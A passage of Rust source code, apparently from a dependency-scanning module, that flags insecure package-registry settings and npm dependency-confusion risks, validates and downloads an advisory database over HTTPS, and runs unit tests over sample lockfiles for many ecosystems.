                    "Revisa el feed, usa HTTPS y controla el orden de las fuentes para evitar confusión de paquetes.",
                    truncate_chars(&url, 160),
                    rel,
                    Some(line),
                    "CWE-829",
                ));
            }
        }
    }
    findings
}

fn check_manager_config(rel: &str, lower_name: &str, content: &str) -> Vec<NativeFinding> {
    let mut findings = Vec::new();
    let lower = content.to_ascii_lowercase();
    let insecure = match lower_name {
        ".npmrc" => regex_is_match(r"(?m)^\s*strict-ssl\s*=\s*false\b", &lower),
        ".yarnrc" => {
            regex_is_match(r"strict-ssl\s+false\b", &lower)
                || regex_is_match(r"--strict-ssl\s+false\b", &lower)
        }
        ".yarnrc.yml" => regex_is_match(r"(?m)^\s*enableStrictSsl\s*:\s*false\b", &lower),
        ".gemrc" => regex_is_match(r"ssl_verify_mode\s*:\s*0\b", &lower),
        "pip.conf" | "pip.ini" => regex_is_match(r"(?m)^\s*trusted-host\s*=", &lower),
        _ => false,
    };
    if insecure {
        findings.push(finding_at(
            format!("Verificación TLS desactivada en {lower_name}"),
            "MEDIUM",
            "confirmed",
            format!("El archivo {rel} desactiva la verificación de certificados del gestor de paquetes."),
            "Reactiva la verificación TLS del gestor de paquetes y elimina excepciones permanentes.",
            format!("{rel}: configuración insegura detectada"),
            rel,
            None,
            "CWE-295",
        ));
    }
    for (index, line) in content.lines().enumerate() {
        let trimmed = line.trim();
        if trimmed.is_empty() || trimmed.starts_with('#') || trimmed.starts_with(';') {
            continue;
        }
        let line_lower = trimmed.to_ascii_lowercase();
        match lower_name {
            ".npmrc" => {
                if let Some((key, value)) = trimmed.split_once('=') {
                    let key = key.trim().to_ascii_lowercase();
                    let value = value.trim();
                    let value_lower = value.to_ascii_lowercase();
                    if key == "registry" || key.starts_with('@') && key.ends_with(":registry") {
                        if value_lower.starts_with("http://") {
                            findings.push(finding_at(
                                format!("Registro npm sin TLS en {key}"),
                                "HIGH",
                                "confirmed",
                                format!("{rel} configura el registro npm por HTTP ({value}); los paquetes podrían manipularse en tránsito."),
                                "Usa HTTPS para todos los registros npm.",
                                truncate_chars(trimmed, 160),
                                rel,
                                Some(index + 1),
                                "CWE-319",
                            ));
                        } else if key == "registry" && value_lower.starts_with("https://") && !value_lower.contains("registry.npmjs.org") {
                            findings.push(finding_at(
                                "Registro npm alternativo en .npmrc".to_string(),
                                "LOW",
                                "potential",
                                format!("{rel} usa un registro npm distinto de npmjs ({value}); confirma que sea un espejo privado confiable."),
                                "Revisa el registro, usa HTTPS y fija la configuración en el repositorio.",
                                truncate_chars(trimmed, 160),
                                rel,
                                Some(index + 1),
                                "CWE-829",
                            ));
                        }
                    }
                }
            }
            ".yarnrc" | ".yarnrc.yml" => {
                if line_lower.contains("registry") && line_lower.contains("http://") {
                    findings.push(finding_at(
                        "Registro yarn sin TLS".to_string(),
                        "HIGH",
                        "confirmed",
                        format!("{rel} configura un registro yarn por HTTP."),
                        "Usa HTTPS para todos los registros de paquetes.",
                        truncate_chars(trimmed, 160),
                        rel,
                        Some(index + 1),
                        "CWE-319",
                    ));
                } else if line_lower.contains("registry") {
                    let is_alt = (line_lower.contains("registry.yarnpkg.com") || line_lower.contains("registry.npmjs.org"))
                        == false;
                    if is_alt && line_lower.contains("https://") {
                        findings.push(finding_at(
                            "Registro yarn alternativo".to_string(),
                            "LOW",
                            "potential",
                            format!("{rel} apunta a un registro distinto del oficial; verifica que sea un espejo privado confiable."),
                            "Revisa el registro, usa HTTPS y fija la configuración en el repositorio.",
                            truncate_chars(trimmed, 160),
                            rel,
                            Some(index + 1),
                            "CWE-829",
                        ));
                    }
                }
            }
            ".gemrc" => {
                if (line_lower.contains("source") || line_lower.contains(":sources:")) && line_lower.contains("http://") {
                    findings.push(finding_at(
                        "Fuente RubyGems sin TLS en .gemrc".to_string(),
                        "HIGH",
                        "confirmed",
                        format!("{rel} declara una fuente de gemas por HTTP."),
                        "Usa únicamente fuentes HTTPS (rubygems.org o espejo privado confiable).",
                        truncate_chars(trimmed, 160),
                        rel,
                        Some(index + 1),
                        "CWE-319",
                    ));
                }
            }
            "pip.conf" | "pip.ini" => {
                if let Some((key, value)) = trimmed.split_once('=') {
                    let key = key.trim().to_ascii_lowercase();
                    let value = value.trim();
                    let value_lower = value.to_ascii_lowercase();
                    if key == "index-url" || key == "extra-index-url" {
                        for url in value_lower.split_whitespace() {
                            if url.starts_with("http://") {
                                findings.push(finding_at(
                                    format!("Índice PyPI sin TLS ({key})"),
                                    "HIGH",
                                    "confirmed",
                                    format!("{rel} configura {key} por HTTP; los paquetes podrían manipularse en tránsito."),
                                    "Usa únicamente índices PyPI HTTPS y verifica hashes.",
                                    truncate_chars(trimmed, 160),
                                    rel,
                                    Some(index + 1),
                                    "CWE-319",
                                ));
                            } else if url.starts_with("https://") && !url.contains("pypi.org") {
                                findings.push(finding_at(
                                    format!("Índice PyPI alternativo ({key})"),
                                    if key == "extra-index-url" { "MEDIUM" } else { "LOW" },
                                    "potential",
                                    format!("{rel} usa un índice PyPI distinto de pypi.org ({url}); un paquete con el mismo nombre en el índice público podría resolverse antes (confusión de dependencias)."),
                                    "Prioriza un único índice confiable, usa `--index-url` explícito y fija hashes; revisa si necesitas `extra-index-url`.",
                                    truncate_chars(trimmed, 160),
                                    rel,
                                    Some(index + 1),
                                    "CWE-427",
                                ));
                            }
                        }
                    }
                }
            }
            _ => {}
        }
    }
    findings
}

fn check_cargo_registry_config(rel: &str, content: &str) -> Vec<NativeFinding> {
    let mut findings = Vec::new();
    let lower = content.to_ascii_lowercase();
    if lower.contains("replace-with") || lower.contains("[registries.") || lower.contains("registry = \"sparse+") {
        findings.push(finding_at(
            "Configuración de registro Cargo alternativa".to_string(),
            "LOW",
            "potential",
            format!("{rel} define registros o reemplazos de fuente para Cargo; verifica que el registro sea confiable y esté fijado en Cargo.lock."),
            "Revisa la configuración, usa HTTPS y confirma las fuentes permitidas en CI.",
            truncate_chars(content.lines().find(|line| !line.trim().is_empty()).unwrap_or("").trim(), 160),
            rel,
            None,
            "CWE-829",
        ));
    }
    if lower.contains("http://") && !lower.contains("http://127.0.0.1") && !lower.contains("http://localhost") {
        findings.push(finding_at(
            "Registro Cargo sin TLS".to_string(),
            "HIGH",
            "confirmed",
            format!("{rel} referencia un registro Cargo por HTTP."),
            "Usa registros HTTPS.",
            format!("{rel}: URL http:// detectada"),
            rel,
            None,
            "CWE-319",
        ));
    }
    findings
}

fn collect_npm_scope_registries(root: &Path, files: &[PathBuf]) -> HashMap<String, String> {
    let mut scopes: HashMap<String, String> = HashMap::new();
    for path in files {
        if file_name(path).to_ascii_lowercase() != ".npmrc" {
            continue;
        }
        let Some(content) = read_text_limited(path, MAX_BUILD_FILE_BYTES) else {
            continue;
        };
        for line in content.lines() {
            let trimmed = line.trim();
            if trimmed.is_empty() || trimmed.starts_with('#') || trimmed.starts_with(';') {
                continue;
            }
            let Some((key, value)) = trimmed.split_once('=') else {
                continue;
            };
            let key = key.trim().to_ascii_lowercase();
            if key.starts_with('@') && key.ends_with(":registry") {
                let scope = key.trim_end_matches(":registry").to_string();
                if let Some(host) = url_host(value.trim()) {
                    scopes.insert(scope, host);
                }
            }
        }
    }
    // La raiz del repo se conserva para futuras extensiones de resolucion por
    // subdirectorio; el chequeo actual usa el ambito global del proyecto.
    let _ = root;
    scopes
}

fn url_host(raw: &str) -> Option<String> {
    url::Url::parse(raw.trim())
        .ok()
        .and_then(|url| url.host_str().map(|host| host.to_ascii_lowercase()))
}

fn check_dependency_confusion(
    root: &Path,
    files: &[PathBuf],
    scopes: &HashMap<String, String>,
) -> Vec<NativeFinding> {
    let mut findings = Vec::new();
    if scopes.is_empty() {
        return findings;
    }
    let mut seen: HashSet<(String, String)> = HashSet::new();
    for path in files {
        if file_name(path).to_ascii_lowercase() != "package-lock.json" {
            continue;
        }
        let rel = relative_path(root, path).replace('\\', "/");
        let Some(content) = read_text_limited(path, MAX_LOCKFILE_BYTES) else {
            continue;
        };
        let Ok(value) = serde_json::from_str::<Value>(&content) else {
            continue;
        };
        let Some(packages) = value.get("packages").and_then(|item| item.as_object()) else {
            continue;
        };
        let mut keys: Vec<&String> = packages.keys().collect();
        keys.sort();
        for key in keys {
            if key.is_empty() {
                continue;
            }
            let name = key
                .rsplit("node_modules/")
                .next()
                .unwrap_or(key)
                .trim_matches('/');
            if !name.starts_with('@') {
                continue;
            }
            let scope = name.split('/').next().unwrap_or("").to_ascii_lowercase();
            let Some(configured_host) = scopes.get(&scope) else {
                continue;
            };
            let Some(meta) = packages.get(key) else {
                continue;
            };
            let Some(resolved) = meta.get("resolved").and_then(|item| item.as_str()) else {
                continue;
            };
            let Some(host) = url_host(resolved) else {
                continue;
            };
            if &host == configured_host {
                continue;
            }
            let version = meta.get("version").and_then(|item| item.as_str()).unwrap_or("");
            if !seen.insert((name.to_string(), version.to_string())) {
                continue;
            }
            findings.push(finding_at(
                format!("Posible confusión de dependencias: {name}"),
                "HIGH",
                "potential",
                format!(
                    "El paquete con ámbito privado '{name}' está configurado para el registro '{}' en .npmrc, pero {} lo resuelve desde '{}' ({}). Un atacante podría publicar un paquete homónimo en el registro público.",
                    configured_host, rel, host, version
                ),
                "Verifica la procedencia del paquete, fija el ámbito a tu registro privado en .npmrc, usa versiones exactas y revisa la integridad en el lockfile.",
                format!("{rel}: {name}@{} resuelto desde {host} (registro configurado: {configured_host})", version),
                &rel,
                None,
                "CWE-427",
            ));
        }
    }
    findings
}

fn regex_is_match(pattern: &str, text: &str) -> bool {
    Regex::new(pattern).map(|re| re.is_match(text)).unwrap_or(false)
}

// ---------------------------------------------------------------------------
// Importacion online opcional (solo bajo consentimiento explicito de la app)
// ---------------------------------------------------------------------------

/// Valida que una URL de actualizacion de avisos use HTTPS (o loopback HTTP
/// para pruebas locales) y no incluya credenciales.
pub fn validate_advisory_url(raw: &str) -> Result<String, String> {
    let trimmed = raw.trim();
    let parsed = url::Url::parse(trimmed)
        .map_err(|error| format!("URL de avisos inválida: {error}"))?;
    let scheme = parsed.scheme().to_ascii_lowercase();
    let host = parsed.host_str().unwrap_or("").to_ascii_lowercase();
    if !parsed.username().is_empty() || parsed.password().is_some() {
        return Err("La URL de avisos no debe incluir credenciales.".to_string());
    }
    if crate::network::is_blocked_host(&host) {
        return Err("La URL de avisos apunta a un host de metadatos o link-local bloqueado.".to_string());
    }
    if scheme == "https" {
        if host.is_empty() {
            return Err("La URL de avisos no tiene host.".to_string());
        }
        return Ok(trimmed.to_string());
    }
    if scheme == "http" && (host == "127.0.0.1" || host == "localhost" || host == "::1") {
        return Ok(trimmed.to_string());
    }
    Err("La actualización de avisos solo permite https:// (o http:// en loopback para pruebas locales).".to_string())
}

/// Descarga una base de avisos JSON (tamano acotado) bajo consentimiento.
pub fn fetch_advisories_text(raw_url: &str) -> Result<String, String> {
    let url = validate_advisory_url(raw_url)?;
    let client = reqwest::blocking::Client::builder()
        .timeout(Duration::from_secs(20))
        .connect_timeout(Duration::from_secs(8))
        // Sin redirecciones: evita que una URL HTTPS válida derive a HTTP,
        // loopback o metadatos fuera del alcance aprobado por el usuario.
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!(
            "ComplianceHarness-Desktop/{} (advisory-update; local)",
            env!("CARGO_PKG_VERSION")
        ))
        .build()
        .map_err(|error| format!("No se pudo preparar la solicitud de avisos: {error}"))?;
    let response = client
        .get(&url)
        .send()
        .map_err(|error| format!("No se pudo descargar la base de avisos: {error}"))?;
    if !response.status().is_success() {
        return Err(format!(
            "El servidor de avisos respondió con estado {}.",
            response.status()
        ));
    }
    if let Some(length) = response.content_length() {
        if length as usize > MAX_ADVISORY_FILE_BYTES {
            return Err(format!(
                "La base de avisos remota supera el límite de {} KB.",
                MAX_ADVISORY_FILE_BYTES / 1024
            ));
        }
    }
    let mut bytes: Vec<u8> = Vec::new();
    response
        .take((MAX_ADVISORY_FILE_BYTES as u64) + 1)
        .read_to_end(&mut bytes)
        .map_err(|error| format!("No se pudo leer la respuesta de avisos: {error}"))?;
    if bytes.len() > MAX_ADVISORY_FILE_BYTES {
        return Err(format!(
            "La base de avisos remota supera el límite de {} KB.",
            MAX_ADVISORY_FILE_BYTES / 1024
        ));
    }
    String::from_utf8(bytes).map_err(|_| "La base de avisos remota no es UTF-8 válida.".to_string())
}

// ---------------------------------------------------------------------------
// Compatibilidad con tests existentes (firmas sin contexto de manifiesto)
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;
    use std::path::PathBuf;

    fn temp_repo(name: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!(
            "harness-native-sca-{}-{}",
            name,
            std::process::id()
        ));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    fn write_rel(dir: &Path, rel: &str, content: &str) {
        let path = dir.join(rel);
        if let Some(parent) = path.parent() {
            fs::create_dir_all(parent).unwrap();
        }
        fs::write(path, content).unwrap();
    }

    fn titles(outcome: &ScaOutcome) -> Vec<String> {
        outcome.findings.iter().map(|finding| finding.title.clone()).collect()
    }

    #[test]
    fn parsea_package_lock_y_detecta_avisos() {
        let dir = temp_repo("npm");
        fs::write(
            dir.join("package-lock.json"),
            r#"{"name":"demo","lockfileVersion":3,"packages":{"":{"name":"demo"},"node_modules/lodash":{"version":"4.17.20"},"node_modules/ejs":{"version":"3.1.6"},"node_modules/express":{"version":"4.19.2"},"node_modules/@scope/pkg":{"version":"1.0.0"}}}"#,
        )
        .unwrap();
        let outcome = assess(&dir);
        let names: Vec<&str> = outcome.dependencies.iter().map(|d| d.name.as_str()).collect();
        assert!(names.contains(&"lodash"));
        assert!(names.contains(&"@scope/pkg"));
        assert_eq!(outcome.dependencies.len(), 4);
        let lodash = outcome.findings.iter().find(|f| f.title.contains("lodash")).expect("lodash");
        assert_eq!(lodash.severity, "HIGH");
        assert!(outcome.findings.iter().any(|f| f.title.contains("ejs") && f.severity == "CRITICAL"));
        assert!(!outcome.findings.iter().any(|f| f.title.contains("express")));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn parsea_gemfile_lock_y_no_marca_versiones_corregidas() {
        let dir = temp_repo("gem");
        fs::write(
            dir.join("Gemfile.lock"),
            "GEM\n  remote: https://rubygems.org/\n  specs:\n    rack (2.2.8)\n    rails (7.1.3)\n      rack (>= 2.2.4)\n\nPLATFORMS\n  ruby\n",
        )
        .unwrap();
        fs::write(dir.join("Gemfile"), "source \"http://rubygems.org\"\ngem \"rack\"\n").unwrap();
        let outcome = assess(&dir);
        assert_eq!(outcome.dependencies.len(), 2);
        assert_eq!(outcome.dependencies[0].name, "rack");
        assert_eq!(outcome.dependencies[0].version, "2.2.8");
        assert!(outcome.findings.iter().any(|f| f.title.contains("Fuente de gemas")));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn parsea_otros_lockfiles() {
        let yarn = "lodash@^4.17.0:\n  version \"4.17.20\"\n  resolved \"https://registry.yarnpkg.com/lodash/-/lodash-4.17.20.tgz\"\n  dependencies:\n    minimist \"^1.2.0\"\n\n\"@babel/core@^7.0.0\":\n  version \"7.24.0\"\n";
        let deps = parse_yarn_lock(yarn, "yarn.lock");
        assert!(deps.iter().any(|d| d.name == "lodash" && d.version == "4.17.20"));
        assert!(deps.iter().any(|d| d.name == "@babel/core" && d.version == "7.24.0"));

        let pnpm = "lockfileVersion: '9.0'\nimporters:\n  .:\n    dependencies:\n      lodash:\n        specifier: ^4.17.0\n        version: 4.17.20\npackages:\n  lodash@4.17.20:\n    resolution: {integrity: sha512-x}\n  '@scope/pkg@1.2.3':\n    resolution: {integrity: sha512-y}\n";
        let deps = parse_pnpm_lock(pnpm, "pnpm-lock.yaml");
        assert!(deps.iter().any(|d| d.name == "lodash" && d.version == "4.17.20"));
        assert!(deps.iter().any(|d| d.name == "@scope/pkg" && d.version == "1.2.3"));

        let req = "requests==2.30.0\n# comment\nPyYAML==5.3.1 ; python_version >= '3.8'\nflask>=2.0\n";
        let deps = parse_requirements(req, "requirements.txt");
        assert_eq!(deps.len(), 2);
        assert!(deps.iter().any(|d| d.name == "requests" && d.version == "2.30.0"));
        assert!(deps.iter().any(|d| d.name == "PyYAML" && d.version == "5.3.1"));

        let go = "module demo\n\nrequire (\n\tgolang.org/x/net v0.1.0 // indirect\n)\nrequire github.com/pkg/errors v0.9.1\n";
        let deps = parse_go_mod(go, "go.mod");
        assert_eq!(deps.len(), 2);
        assert!(deps.iter().any(|d| d.name == "github.com/pkg/errors" && d.version == "v0.9.1"));
        assert!(deps.iter().any(|d| d.name == "golang.org/x/net" && d.direct == Some(false)));
        assert!(deps.iter().any(|d| d.name == "github.com/pkg/errors" && d.direct == Some(true)));

        let csproj = "<Project><ItemGroup><PackageReference Include=\"Newtonsoft.Json\" Version=\"13.0.3\" /><PackageReference Version=\"8.0.0\" Include=\"Serilog\" /></ItemGroup></Project>";
        let deps = parse_csproj(csproj, "App.csproj");
        assert_eq!(deps.len(), 2);
        assert!(deps.iter().any(|d| d.name == "Serilog" && d.version == "8.0.0"));

        let cargo = "[[package]]\nname = \"demo\"\nversion = \"0.1.0\"\n\n[[package]]\nname = \"serde\"\nversion = \"1.0.0\"\n";
        let deps = parse_cargo_lock(cargo, "Cargo.lock");
        assert_eq!(deps.len(), 2);

        let composer = r#"{"packages":[{"name":"vendor/lib","version":"v1.2.3"}]}"#;
        let deps = parse_composer_lock(composer, "composer.lock");
        assert_eq!(deps.len(), 1);
        assert_eq!(deps[0].ecosystem, "packagist");

        let pyproject = "[tool.poetry.dependencies]\npython = \"^3.11\"\nrequests = \"^2.30.0\"\nPyYAML = { version = \"5.3.1\" }\n";
        let deps = parse_pyproject(pyproject, "pyproject.toml");
        assert!(deps.iter().any(|d| d.name == "requests" && d.version == "2.30.0"));
        assert!(deps.iter().any(|d| d.name == "PyYAML" && d.version == "5.3.1"));
        assert!(!deps.iter().any(|d| d.name == "python"));
    }

    #[test]
    fn avisos_respetan_rangos_de_version() {
        let dir = temp_repo("advisories");
        fs::write(
            dir.join("requirements.txt"),
            "requests==2.30.0\nPyYAML==5.4\nrequests==2.31.0\n",
        )
        .unwrap();
        let outcome = assess(&dir);
        assert!(outcome.findings.iter().any(|f| f.title.contains("requests") && f.title.contains("2.30.0")));
        assert!(!outcome.findings.iter().any(|f| f.title.contains("requests") && f.title.contains("2.31.0")));
        assert!(!outcome.findings.iter().any(|f| f.title.contains("PyYAML")));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn compara_versiones_y_calcula_cvss() {
        assert!(version_lt(&parse_version("1.2.9").unwrap(), &parse_version("1.10.0").unwrap()));
        assert!(version_lt(&parse_version("v2.0").unwrap(), &parse_version("2.0.0").unwrap()) == false);
        assert!(version_lt(&parse_version("2.0.0-rc1").unwrap(), &parse_version("2.0.0").unwrap()) == false);
        assert_eq!(
            cvss3_base_score("CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"),
            Some(9.8)
        );
        assert_eq!(
            cvss3_base_score("CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N"),
            Some(6.1)
        );
        assert_eq!(cvss3_base_score("invalido"), None);
    }

    #[test]
    fn parsea_nuevos_lockfiles_y_dependencias_directas_transitivas() {
        let dir = temp_repo("nuevos-lockfiles");
        write_rel(&dir, "package.json", r#"{"dependencies":{"express":"^4.19.2","qs":"^6.11.0"}}"#);
        write_rel(
            &dir,
            "package-lock.json",
            r#"{
  "lockfileVersion": 3,
  "packages": {
    "": {"dependencies": {"express": "^4.19.2", "qs": "^6.11.0"}},
    "node_modules/express": {"version": "4.19.2", "dependencies": {"qs": "6.11.0"}},
    "node_modules/qs": {"version": "6.11.0"}
  }
}"#,
        );
        write_rel(&dir, "requirements.txt", "requests==2.31.0\n");
        write_rel(
            &dir,
            "pyproject.toml",
            "[tool.poetry.dependencies]\npython = \"^3.11\"\nrequests = \"^2.31.0\"\n[project]\nname = \"demo\"\ndependencies = [\"click>=8.1.0\"]\n",
        );
        write_rel(
            &dir,
            "uv.lock",
            "version = 1\n[[package]]\nname = \"requests\"\nversion = \"2.31.0\"\n[[package]]\nname = \"click\"\nversion = \"8.1.7\"\n[[package]]\nname = \"urllib3\"\nversion = \"2.2.1\"\n",
        );
        write_rel(&dir, "Pipfile", "[packages]\nflask = \"*\"\n[dev-packages]\npytest = \"*\"\n");
        write_rel(
            &dir,
            "Pipfile.lock",
            r#"{"default":{"flask":{"version":"==3.0.3"},"werkzeug":{"version":"==3.0.4"}},"develop":{"pytest":{"version":"==8.2.0"}}}"#,
        );
        write_rel(
            &dir,
            "poetry.lock",
            "[[package]]\nname = \"flask\"\nversion = \"3.0.3\"\n[package.dependencies]\nwerkzeug = \">=3.0.0\"\n\n[[package]]\nname = \"werkzeug\"\nversion = \"3.0.4\"\n",
        );
        write_rel(&dir, "deno.json", r#"{"imports":{"lodash":"npm:lodash@^4.17.21","path":"jsr:@std/path@^1.0.0"}}"#);
        write_rel(
            &dir,
            "deno.lock",
            r#"{"version":"4","packages":{"npm:lodash@4.17.21":{},"jsr:@std/path@1.0.0":{},"npm:minimist@1.2.8":{}}}"#,
        );
        write_rel(&dir, "gradle.lockfile", "org.example:lib:1.2.3=runtimeClasspath\norg.example:test-lib:2.0.0=testRuntimeClasspath\nempty=\n");
        write_rel(&dir, "build.gradle", "dependencies { implementation 'org.example:lib:1.2.3' }\n");
        write_rel(&dir, "packages.config", "<?xml version=\"1.0\"?><packages><package id=\"Newtonsoft.Json\" version=\"12.0.3\" targetFramework=\"net8.0\" /></packages>\n");
        write_rel(
            &dir,
            "Podfile.lock",
            "PODS:\n  - Alamofire (5.8.1)\n  - Firebase/CoreOnly (10.0.0):\n    - FirebaseCore (= 10.0.0)\n\nDEPENDENCIES:\n  - Alamofire\n  - Firebase/CoreOnly\n",
        );
        write_rel(&dir, "mix.exs", "defp deps do\n  [{:plug, \"~> 1.15\"}, {:phoenix, \"~> 1.7\"}]\nend\n");
        write_rel(
            &dir,
            "mix.lock",
            "%{\n  \"hex:plug\": {:hex, :plug, \"1.16.0\", \"sha256\", [:mix], [], \"hexpm\", \"sha256\"},\n  \"hex:phoenix\": {:hex, :phoenix, \"1.7.12\", \"sha256\", [:mix], [], \"hexpm\", \"sha256\"},\n  \"hex:castore\": {:hex, :castore, \"1.0.9\", \"sha256\", [:mix], [], \"hexpm\", \"sha256\"}\n}\n",
        );
        write_rel(
            &dir,
            "pubspec.lock",
            "packages:\n  http:\n    dependency: \"direct main\"\n    description:\n      name: http\n    source: hosted\n    version: \"1.2.1\"\n  async:\n    dependency: transitive\n    description:\n      name: async\n    source: hosted\n    version: \"2.11.0\"\n",
        );
        write_rel(&dir, "composer.json", r#"{"require":{"vendor/direct":"^1.0"},"require-dev":{"vendor/dev":"^2.0"}}"#);
        write_rel(
            &dir,
            "composer.lock",
            r#"{"packages":[{"name":"vendor/direct","version":"v1.1.0","require":{"vendor/transitive":"^3.0"}},{"name":"vendor/transitive","version":"v3.2.0"}],"packages-dev":[{"name":"vendor/dev","version":"v2.0.0"}]}"#,
        );
        // bun.lockb: binario con cadenas embebidas (formato simplificado).
        let bun_bytes = b"\x00\x01bun-lock\x02lodash@4.17.21\x00express@4.19.2\x00qs@6.11.0\x00";
        fs::write(dir.join("bun.lockb"), bun_bytes).unwrap();
        write_rel(
            &dir,
            "package.json",
            r#"{"dependencies":{"express":"^4.19.2","qs":"^6.11.0","lodash":"^4.17.21"}}"#,
        );

        let outcome = assess(&dir);
        let find = |ecosystem: &str, name: &str| -> DependencyInventory {
            outcome
                .dependencies
                .iter()
                .find(|dep| dep.ecosystem == ecosystem && dep.name == name)
                .unwrap_or_else(|| panic!("falta {ecosystem}/{name} en {:?}", outcome.dependencies))
                .clone()
        };
        // npm package-lock: express es directa y qs aparece como directa por package.json; la ruta de qs queda root > qs.
        let express = find("npm", "express");
        assert_eq!(express.direct, Some(true));
        assert!(express.path.as_deref().unwrap_or("").starts_with("root > express"));
        // uv: directas desde pyproject; urllib3 transitiva sin ruta.
        let requests = find("pypi", "requests");
        assert_eq!(requests.version, "2.31.0");
        assert_eq!(requests.direct, Some(true));
        let urllib3 = outcome
            .dependencies
            .iter()
            .find(|dep| dep.ecosystem == "pypi" && dep.name == "urllib3" && dep.source == "uv.lock")
            .expect("urllib3 uv");
        assert_eq!(urllib3.direct, Some(false));
        // Pipfile.lock: flask directa (Pipfile), werkzeug transitiva.
        let flask_lock = outcome
            .dependencies
            .iter()
            .find(|dep| dep.source == "Pipfile.lock" && dep.name == "flask")
            .expect("flask pipfile");
        assert_eq!(flask_lock.version, "3.0.3");
        assert_eq!(flask_lock.direct, Some(true));
        let werkzeug_lock = outcome
            .dependencies
            .iter()
            .find(|dep| dep.source == "Pipfile.lock" && dep.name == "werkzeug")
            .expect("werkzeug pipfile");
        assert_eq!(werkzeug_lock.direct, Some(false));
        // poetry.lock: ruta real flask > werkzeug.
        let werkzeug_poetry = outcome
            .dependencies
            .iter()
            .find(|dep| dep.source == "poetry.lock" && dep.name == "werkzeug")
            .expect("werkzeug poetry");
        assert_eq!(werkzeug_poetry.direct, Some(false));
        assert_eq!(werkzeug_poetry.path.as_deref(), Some("root > flask > werkzeug"));
        // deno
        let lodash_deno = find("npm", "lodash");
        let _ = lodash_deno;
        assert!(outcome.dependencies.iter().any(|dep| dep.source == "deno.lock" && dep.name == "lodash" && dep.direct == Some(true)));
        assert!(outcome.dependencies.iter().any(|dep| dep.source == "deno.lock" && dep.name == "minimist" && dep.direct == Some(false)));
        assert!(outcome.dependencies.iter().any(|dep| dep.source == "deno.lock" && dep.name == "@std/path" && dep.ecosystem == "jsr"));
        // gradle
        let gradle_lib = outcome.dependencies.iter().find(|dep| dep.source == "gradle.lockfile" && dep.name == "org.example:lib").expect("gradle lib");
        assert_eq!(gradle_lib.ecosystem, "maven");
        assert_eq!(gradle_lib.direct, Some(true));
        let gradle_test = outcome.dependencies.iter().find(|dep| dep.source == "gradle.lockfile" && dep.name == "org.example:test-lib").expect("gradle test");
        assert_eq!(gradle_test.direct, Some(false));
        // packages.config
        let nuget = outcome.dependencies.iter().find(|dep| dep.source == "packages.config" && dep.name == "Newtonsoft.Json").expect("packages.config");
        assert_eq!(nuget.version, "12.0.3");
        // Podfile.lock
        let pod = outcome.dependencies.iter().find(|dep| dep.source == "Podfile.lock" && dep.name == "Alamofire").expect("pod");
        assert_eq!(pod.version, "5.8.1");
        assert_eq!(pod.direct, Some(true));
        assert!(!outcome.dependencies.iter().any(|dep| dep.source == "Podfile.lock" && dep.version.starts_with('=')));
        // mix.lock
        let plug = outcome.dependencies.iter().find(|dep| dep.source == "mix.lock" && dep.name == "plug").expect("plug");
        assert_eq!(plug.ecosystem, "hex");
        assert_eq!(plug.direct, Some(true));
        let castore = outcome.dependencies.iter().find(|dep| dep.source == "mix.lock" && dep.name == "castore").expect("castore");
        assert_eq!(castore.direct, Some(false));
        // pubspec.lock
        let http_pub = outcome.dependencies.iter().find(|dep| dep.source == "pubspec.lock" && dep.name == "http").expect("http pub");
        assert_eq!(http_pub.ecosystem, "pub");
        assert_eq!(http_pub.direct, Some(true));
        let async_pub = outcome.dependencies.iter().find(|dep| dep.source == "pubspec.lock" && dep.name == "async").expect("async pub");
        assert_eq!(async_pub.direct, Some(false));
        // composer.lock completo con ruta
        let transitive = outcome.dependencies.iter().find(|dep| dep.source == "composer.lock" && dep.name == "vendor/transitive").expect("composer transitive");
        assert_eq!(transitive.direct, Some(false));
        assert_eq!(transitive.path.as_deref(), Some("root > vendor/direct > vendor/transitive"));
        // bun.lockb binario
        assert!(outcome.dependencies.iter().any(|dep| dep.source == "bun.lockb" && dep.name == "lodash" && dep.version == "4.17.21" && dep.direct == Some(true)));
        assert!(outcome.dependencies.iter().any(|dep| dep.source == "bun.lockb" && dep.name == "qs" && dep.direct == Some(true)));
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn importa_avisos_propios_y_osv_con_cvss() {
        let dir = temp_repo("avisos-importados");
        write_rel(
            &dir,
            ".compliance-harness/advisories.json",
            r#"{
  "version": "2026.12-test",
  "advisories": [
    {"id": "TEST-NPM-0001", "ecosystem": "npm", "package": "left-pad", "title": "Aviso propio de prueba", "severity": "HIGH", "vulnerableBelow": "1.3.0", "remediation": "Actualiza left-pad.", "reference": "https://example.invalid/TEST-NPM-0001", "cwe": "CWE-79", "cvss": 7.5, "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H"}
  ]
}"#,
        );
        write_rel(&dir, "package-lock.json", r#"{"lockfileVersion":3,"packages":{"":{"dependencies":{"left-pad":"1.2.0"}},"node_modules/left-pad":{"version":"1.2.0"}}}"#);
        write_rel(&dir, "requirements.txt", "demo-pkg==1.5.0\n");
        let external = dir.join("osv-import.json");
        fs::write(
            &external,
            r#"[
  {
    "id": "OSV-2026-0001",
    "summary": "Fallo de prueba en demo-pkg",
    "details": "Detalle",
    "database_specific": {"severity": "HIGH", "cwe_ids": ["CWE-400"]},
    "severity": [{"type": "CVSS_V3", "score": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H"}],
    "references": [{"type": "ADVISORY", "url": "https://osv.dev/vulnerability/OSV-2026-0001"}],
    "affected": [
      {
        "package": {"ecosystem": "PyPI", "name": "demo-pkg"},
        "ranges": [{"type": "SEMVER", "events": [{"introduced": "1.0.0"}, {"fixed": "2.0.0"}]}]
      }
    ]
  }
]"#,
        )
        .unwrap();
        let summary = parse_advisory_json(&fs::read_to_string(&external).unwrap(), "osv-import.json").expect("parse osv");
        assert_eq!(summary.count, 1);
        assert_eq!(summary.ecosystems, vec!["pypi".to_string()]);
        assert_eq!(summary.version, "importada");

